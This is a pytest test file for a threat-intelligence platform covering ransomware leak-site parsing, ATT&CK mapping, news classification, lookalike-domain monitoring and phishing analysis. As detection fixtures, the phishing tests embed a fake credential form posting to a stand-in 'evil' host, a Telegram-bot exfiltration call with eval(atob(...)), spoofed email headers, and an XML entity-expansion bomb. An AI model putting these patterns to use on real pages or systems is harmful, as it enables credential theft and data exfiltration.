"""Phase 5: ransomware intelligence, ATT&CK mapping, cyber news, brand monitoring, phishing analyzer."""
import uuid
from datetime import datetime, timedelta, timezone

import pytest
from sqlalchemy import text

from conftest import audit_rows, login, make_user, owner_engine
from test_asm import verified_target


def reset_threat():
    with owner_engine.connect() as c:
        for t in ("rw_victims", "rw_groups", "attack_groups", "attack_techniques", "news_items", "phish_feed"):
            c.execute(text(f"DELETE FROM {t}"))


# ------------------------------------------------------------------ parsers
def test_ransomware_parsers_drop_onion_links_and_screenshots():
    from app.threat.feeds import parse_groups, parse_victims

    g = parse_groups([{"name": "lockbit3", "altname": "LockBit Black, LockBit 3.0", "added_date": "2022-06-29",
                       "description": "x", "tools": "{'Exfiltration': ['Rclone']}", "url": "https://www.ransomware.live/group/lockbit3"}])[0]
    assert g["altnames"] == ["LockBit Black", "LockBit 3.0"] and g["tools"] == {"Exfiltration": ["Rclone"]}
    v = parse_victims([{"group": "akira", "victim": "Example Corp", "domain": "www.Example.com", "country": "id", "activity": "Manufacturing",
                        "attackdate": "2026-11-20T00:00:00+00:00", "discovered": "2026-11-21T01:00:00+00:00",
                        "claim_url": "http://abc.onion/x", "screenshot": "https://images/x.png", "url": "https://www.ransomware.live/id/x"}])[0]
    assert v["domain"] == "example.com" and v["country"] == "ID" and v["sector"] == "Manufacturing"
    assert "claim_url" not in v and "screenshot" not in v and ".onion" not in str(v)


def test_attack_parsing_and_group_linking():
    from app.db import system_tx
    from app.models.threat import RwGroup
    from app.threat.feeds import link_groups_to_attack, parse_attack, store_victims, parse_victims

    reset_threat()
    bundle = {"objects": [
        {"type": "attack-pattern", "id": "ap--1", "name": "Data Encrypted for Impact", "kill_chain_phases": [{"kill_chain_name": "mitre-attack", "phase_name": "impact"}],
         "external_references": [{"source_name": "mitre-attack", "external_id": "T1486", "url": "https://attack.mitre.org/techniques/T1486"}]},
        {"type": "malware", "id": "mw--1", "name": "LockBit 3.0", "x_mitre_aliases": ["LockBit 3.0", "LockBit Black"], "description": "Ransomware (Citation: X)",
         "external_references": [{"source_name": "mitre-attack", "external_id": "S1202"}]},
        {"type": "relationship", "relationship_type": "uses", "source_ref": "mw--1", "target_ref": "ap--1"},
        {"type": "malware", "id": "mw--2", "name": "Old", "revoked": True, "external_references": [{"source_name": "mitre-attack", "external_id": "S0001"}]},
    ]}
    techniques, actors = parse_attack(bundle)
    assert techniques[0]["id"] == "T1486" and techniques[0]["tactics"] == ["impact"]
    assert [a["id"] for a in actors] == ["S1202"] and actors[0]["techniques"] == ["T1486"] and "Citation" not in actors[0]["description"]
    with owner_engine.connect() as c:
        c.execute(text("INSERT INTO attack_groups (id, kind, name, aliases, techniques, description) VALUES ('S1202','software','LockBit 3.0', ARRAY['LockBit Black'], ARRAY['T1486'], 'LockBit 3.0 is a ransomware family'),"
                       "('G0100','group','Inception', '{}', '{}', 'Inception is a cyber espionage group')"))
        c.execute(text("INSERT INTO attack_techniques (id, name, tactics) VALUES ('T1486','Data Encrypted for Impact', ARRAY['impact'])"))
        c.execute(text("INSERT INTO rw_groups (name, altnames) VALUES ('lockbit3', '{}'), ('play', '{}'), ('Inception', '{}')"))
    link_groups_to_attack()
    with system_tx() as db:
        assert db.get(RwGroup, "lockbit3").attack_ids == ["S1202"]
        assert db.get(RwGroup, "play").attack_ids == []
        assert db.get(RwGroup, "Inception").attack_ids == []
    store_victims(parse_victims([{"group": "lockbit3", "victim": "A Co", "discovered": datetime.now(timezone.utc).isoformat(), "activity": "Healthcare"}]))
    from app.threat.ransomware import group_profile

    with system_tx() as db:
        p = group_profile(db, "lockbit3")
    assert p["claims_12m"] == 1 and p["techniques"][0]["id"] == "T1486"


def test_news_parsing_classification_and_dedup():
    from app.threat.feeds import classify, parse_feed, store_news

    reset_threat()
    rss = b"""<?xml version="1.0"?><rss version="2.0"><channel>
      <item><title>Critical Fortinet FortiOS flaw CVE-2099-1234 actively exploited</title><link>https://a.example/1</link>
        <description>&lt;p&gt;Attackers exploit a zero-day in FortiGate.&lt;/p&gt;</description><pubDate>Mon, 30 Nov 2026 10:00:00 GMT</pubDate></item>
      <item><title>Akira ransomware gang claims attack on retailer</title><link>https://a.example/2</link><pubDate>Mon, 30 Nov 2026 11:00:00 GMT</pubDate></item>
    </channel></rss>"""
    items = parse_feed(rss, "Source A")
    assert len(items) == 2 and items[0]["summary"] == "Attackers exploit a zero-day in FortiGate."
    atom = b"""<feed xmlns="http://www.w3.org/2005/Atom"><entry><title>FortiOS flaw CVE-2099-1234 exploited, critical</title>
      <link rel="alternate" href="https://b.example/x"/><updated>2026-11-30T12:00:00Z</updated></entry></feed>"""
    dup = parse_feed(atom, "Source B")
    c = classify(items[0]["title"], items[0]["summary"], actors=[], kev={"CVE-2099-1234"})
    assert {"vulnerability", "exploit"} <= set(c["categories"]) and c["cve_ids"] == ["CVE-2099-1234"]
    assert "Fortinet" in c["technologies"] and c["severity"] >= 80
    import re
    assert classify(items[1]["title"], None, actors=[("Akira", re.compile(r"\bAkira\s+(ransomware|gang)", re.I))], kev=set())["actors"] == ["Akira"]
    assert store_news(items, actors=[], kev=set()) == 2
    assert store_news(dup, actors=[], kev=set()) == 0          # same story from another source is merged
    with owner_engine.connect() as c2:
        also = c2.execute(text("SELECT also_reported FROM news_items WHERE url='https://a.example/1'")).scalar()
    assert also == [{"source": "Source B", "url": "https://b.example/x"}]


def test_news_parser_rejects_entity_expansion():
    from defusedxml import EntitiesForbidden
    from app.threat.feeds import parse_feed

    bomb = b'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;">]><rss><channel><item><title>&b;</title></item></channel></rss>'
    with pytest.raises(EntitiesForbidden):
        parse_feed(bomb, "x")


# ------------------------------------------------------------------ brand
def test_lookalike_generation_similarity_and_scoring():
    from app.threat.brand import Candidate, candidate_domains, permutations, score, similarity

    p = permutations("emprit")
    assert p["emprlt"] == "replacement" or p.get("emprlt") in ("homoglyph", "replacement")
    assert p["empirt"] == "transposition" and p["empit"] == "omission" and p["emprit-login"] == "keyword"
    doms = candidate_domains("emprit", {"co.id"})
    assert doms["emprit.com"] == ("tld-swap", "emprit") and "emprit.co.id" in doms
    assert similarity("emprit", "emprlt") == 83 and similarity("emprit", "emprit") == 100
    c = Candidate("emprit-login.com", "emprit", "keyword", {"permutation", "openphish"})
    risk, factors = score(c, 75, {"MX": ["mx.x"]}, {"registered": (datetime.now(timezone.utc) - timedelta(days=3)).isoformat()},
                          {"login_form": True, "brand_mention": True}, own={"emprit.co.id"})
    assert risk == "high" and sum(f["points"] for f in factors) >= 100
    risk, factors = score(Candidate("emprit.net", "emprit", "tld-swap", {"permutation"}), 100, {}, {}, {"redirects_to": "emprit.co.id"},
                          own={"emprit.co.id"})
    assert risk == "info" and any(f["points"] < 0 for f in factors)


def test_brand_store_creates_findings_and_resolves_on_nxdomain(tenant_a, tenant_b, monkeypatch):
    from app.threat import brand

    verified_target(tenant_a, "emprit-example.co.id")
    c = brand.Candidate("emprit-example-login.com", "emprit-example", "keyword", {"permutation"})
    rec = {"A": ["203.0.113.9"], "MX": ["mx.evil.test"]}
    web = {"login_form": True, "brand_mention": True}
    rd = {"registered": datetime.now(timezone.utc).isoformat(), "registrar": "Example Registrar", "registrar_abuse": "abuse@registrar.test"}
    risk, factors = brand.score(c, 70, rec, rd, web, {"emprit-example.co.id"})
    stats = brand.store(tenant_a, [(c, rec, rd, web, 70, risk, factors)], checked={c.domain})
    assert stats["new"] == 1 and risk == "high"
    ca = login(make_user(tenant_a, "company_admin"))
    items = ca.get("/api/v1/brand/domains").json()["items"]
    assert len(items) == 1 and items[0]["risk"] == "high" and items[0]["finding_id"]
    detail = ca.get(f"/api/v1/brand/domains/{items[0]['id']}").json()
    assert any("abuse@registrar.test" in s for s in detail["takedown"]) and detail["events"][0]["kind"] == "detected"
    f = ca.get(f"/api/v1/findings/{items[0]['finding_id']}").json()
    assert f["rule_id"] == "brand.lookalike_domain" and f["severity"] == "high" and f["validator"] == "brand.lookalike"
    assert f["rule"]["validator"] == "brand.lookalike"
    # other tenant sees nothing
    assert login(make_user(tenant_b, "company_admin")).get("/api/v1/brand/domains").json()["items"] == []
    # analyst workflow: benign needs a reason and mirrors onto the finding as false positive
    an = login(make_user(tenant_a, "security_analyst"))
    assert an.post(f"/api/v1/brand/domains/{items[0]['id']}/status", json={"status": "benign"}).status_code == 422
    assert an.post(f"/api/v1/brand/domains/{items[0]['id']}/status", json={"status": "takedown_requested", "note": "sent to registrar"}).status_code == 200
    # the domain disappears: NXDOMAIN is positive evidence -> taken down + finding resolved
    monkeypatch.setattr(brand, "registered", lambda d: None)
    stats = brand.store(tenant_a, [], checked={c.domain})
    assert stats["gone"] == 1
    d = ca.get(f"/api/v1/brand/domains/{items[0]['id']}").json()
    assert d["status"] == "taken_down" and d["active"] is False
    assert ca.get(f"/api/v1/findings/{items[0]['finding_id']}").json()["status"] == "resolved"
    assert audit_rows("action = 'brand.status_changed'")


# ------------------------------------------------------------------ ransomware correlation
def test_leak_site_claims_become_findings_to_verify_and_sector_is_context(tenant_a, tenant_b):
    from app.threat.feeds import parse_victims, store_victims
    from app.threat.ransomware import match_tenant_claims

    reset_threat()
    verified_target(tenant_a, "claimed-example.co.id")
    now = datetime.now(timezone.utc).isoformat()
    store_victims(parse_victims([
        {"group": "akira", "victim": "Claimed Example", "domain": "claimed-example.co.id", "country": "ID", "activity": "Financial Services", "discovered": now, "url": "https://www.ransomware.live/id/1"},
        {"group": "akira", "victim": "Other Bank", "country": "ID", "activity": "Financial Services", "discovered": now},
        {"group": "qilin", "victim": "Third Bank", "country": "SG", "activity": "Financial Services", "discovered": now},
    ]))
    assert match_tenant_claims() == 1
    assert match_tenant_claims() == 0                      # idempotent
    ca = login(make_user(tenant_a, "company_admin"))
    claims = ca.get("/api/v1/findings?category=ransomware").json()["items"]
    assert len(claims) == 1 and claims[0]["severity"] == "critical" and claims[0]["validator"] == "ransomware.listing"
    detail = ca.get(f"/api/v1/findings/{claims[0]['id']}").json()
    assert detail["confidence"] == "firm" and "not proof" in detail["details"]["note"]
    assert ca.put("/api/v1/threat/profile", json={"sector": "Financial Services", "countries": ["id"], "brand_keywords": ["Claimed", "ab"]}).status_code == 200
    ov = ca.get("/api/v1/ransomware/overview").json()
    assert ov["sector"]["claims"] == 3 and ov["country"]["claims"] == 2 and "does not mean" in ov["disclaimer"]
    assert ov["exposure"]["claims"][0]["group"] == "akira"
    prof = ca.get("/api/v1/threat/profile").json()
    assert prof["brand_keywords"] == ["claimed"] and prof["countries"] == ["ID"]
    assert login(make_user(tenant_b, "company_admin")).get("/api/v1/findings?category=ransomware").json()["items"] == []
    an = login(make_user(tenant_a, "security_analyst"))
    assert an.put("/api/v1/threat/profile", json={"sector": "x"}).status_code == 403
    assert an.get("/api/v1/ransomware/claims?days=7").json()["total"] == 3


# ------------------------------------------------------------------ phishing analyzer
def test_verdict_requires_strong_evidence_for_malicious():
    from app.threat.phishing import Report, verdict

    r = Report(completed=True)
    r.add("domain_new", 25, "new")
    r.add("password_form", 15, "pw")
    r.add("external_form_action", 20, "ext")
    assert verdict(r)[0] == "suspicious"                   # 60 points but no strong indicator
    r.add("feed_listed_url", 60, "listed", strong=True)
    assert verdict(r)[:2] == ("malicious", "high")
    empty = Report()
    assert verdict(empty)[0] == "inconclusive"             # nothing reachable, nothing found
    ok = Report(completed=True)
    ok.add("domain_established", -10, "old")
    assert verdict(ok)[0] == "benign"


def test_page_checks_detect_credential_impersonation_and_js():
    from app.threat.phishing import Report, page_checks

    html = (b"<html><head><title>Microsoft 365 Sign in</title></head><body><form action='https://collector.evil.test/p.php'>"
            b"<input type=password name=p></form><script>fetch('https://api.telegram.org/bot123/sendMessage');"
            b"eval(atob('YWxlcnQoMSk='))</script></body></html>")
    rep = Report(completed=True)
    info = page_checks(rep, html, "https://secure-login.example-phish.test/", ["microsoft"], own=set())
    ids = {i["id"] for i in rep.indicators}
    assert {"password_form", "credential_impersonation", "external_form_action", "js_exfil_telegram", "js_eval_decode"} <= ids
    assert rep.strong and info["title"] == "Microsoft 365 Sign in"


def test_email_header_analysis(tenant_a, monkeypatch):
    from app.threat import phishing

    verified_target(tenant_a, "acmebank-example.co.id")
    monkeypatch.setattr(phishing, "spf_check", lambda d, ip, *a, **k: "fail")
    monkeypatch.setattr(phishing, "dmarc_policy", lambda d: None)
    monkeypatch.setattr(phishing, "domain_checks", lambda rep, host, own, brands, labels: {"host": host})
    headers = """Received: from mail.evil.test (mail.evil.test [185.220.101.23]) by mx.acmebank-example.co.id with ESMTP
Authentication-Results: mx.acmebank-example.co.id; spf=fail smtp.mailfrom=gmail.com; dkim=none; dmarc=fail header.from=gmail.com
From: "Acmebank-example IT Support" <helpdesk.acme@gmail.com>
Reply-To: payments@collector.test
Return-Path: <bounce@gmail.com>
Subject: Password expires today
Message-ID: <x@evil.test>
"""
    an = login(make_user(tenant_a, "security_analyst"))
    r = an.post("/api/v1/phishing/analyze", json={"type": "email", "value": headers})
    assert r.status_code == 201, r.text
    body = r.json()
    ids = {i["id"] for i in body["indicators"]}
    assert {"spf_fail", "dmarc_fail", "reply_to_mismatch", "display_name_spoof"} <= ids
    assert body["verdict"] in ("malicious", "suspicious") and body["evidence"]["email"]["originating_ip"] == "185.220.101.23"
    assert "Received" not in str(body["evidence"].get("raw", ""))           # raw headers are not stored
    assert an.post("/api/v1/phishing/analyze", json={"type": "email", "value": "hello world"}).status_code == 422
    assert an.post("/api/v1/phishing/analyze", json={"type": "url", "value": "ftp://x"}).status_code in (201, 422)
    assert len(an.get("/api/v1/phishing/analyses").json()["items"]) >= 1


# ------------------------------------------------------------------ news API
def test_news_bookmarks_are_personal_and_relevance_uses_inventory(tenant_a):
    reset_threat()
    with owner_engine.connect() as c:
        c.execute(text("INSERT INTO news_items (url, title_key, source, title, published, technologies, categories) VALUES "
                       "('https://n/1','k1','S','nginx bug', now(), ARRAY['nginx'], ARRAY['vulnerability']),"
                       "('https://n/2','k2','S','Other story', now(), '{}', ARRAY['general'])"))
        aid = c.execute(text("INSERT INTO assets (tenant_id, kind, value, attribution, confidence) VALUES (:t,'web','https://w.example','confirmed',90) RETURNING id"),
                        {"t": tenant_a}).scalar()
        c.execute(text("INSERT INTO software (tenant_id, asset_id, vendor, product, display_name, version, source) VALUES (:t,:a,'f5','nginx','nginx','1.0','header')"),
                  {"t": tenant_a, "a": aid})
    u1, u2 = login(make_user(tenant_a, "security_analyst")), login(make_user(tenant_a, "security_analyst"))
    rel = u1.get("/api/v1/news?relevant=true").json()["items"]
    assert [i["title"] for i in rel] == ["nginx bug"] and "inventory" in rel[0]["relevance_reasons"][0]
    nid = rel[0]["id"]
    assert u1.post(f"/api/v1/news/{nid}/bookmark").status_code == 201
    assert [i["id"] for i in u1.get("/api/v1/news?bookmarked=true").json()["items"]] == [nid]
    assert u2.get("/api/v1/news?bookmarked=true").json()["items"] == []
    ov = u1.get("/api/v1/overview").json()
    assert ov["exposure"]["threat_highlights"]["news"][0]["title"] == "nginx bug"


def test_brand_validator_uses_dns(monkeypatch):
    from app.revalidation import registry
    from app.scanning.scope import Scope
    from app.threat import brand

    t = registry.Target(uuid.uuid4(), "brand.lookalike_domain", "evil-example.com", "domain", "evil-example.com", None, "evil-example.com",
                        None, "/", None, Scope([]), details={"domain": "evil-example.com"})
    monkeypatch.setattr(brand, "registered", lambda d: None)
    assert registry.VALIDATORS["brand.lookalike"].run(t).outcome == "fixed"
    monkeypatch.setattr(brand, "registered", lambda d: {"A": ["203.0.113.1"]})
    assert registry.VALIDATORS["brand.lookalike"].run(t).outcome == "present"
    assert registry.VALIDATORS["ransomware.listing"].run(t).outcome == "inconclusive"


def test_brand_impersonation_detection_avoids_legitimate_names():
    from app.threat.phishing import Report, domain_checks, impersonated

    brands = ["paypal", "microsoft", "dana", "mandiri"]
    assert impersonated("paypa1-secure", brands) == ["paypal"]
    assert impersonated("rnicrosoft", brands) == ["microsoft"]
    assert impersonated("mandiri-login", brands) == ["mandiri"]
    assert impersonated("danamon", brands) == []          # a different, legitimate bank
    assert impersonated("paypal", brands) == []           # the brand itself
    rep = Report()
    info = domain_checks(rep, "kie3ei-5.example-user.workers.dev", set(), brands, [])
    assert info["shared_platform"] == "workers.dev" and not any(i["weight"] < 0 for i in rep.indicators)
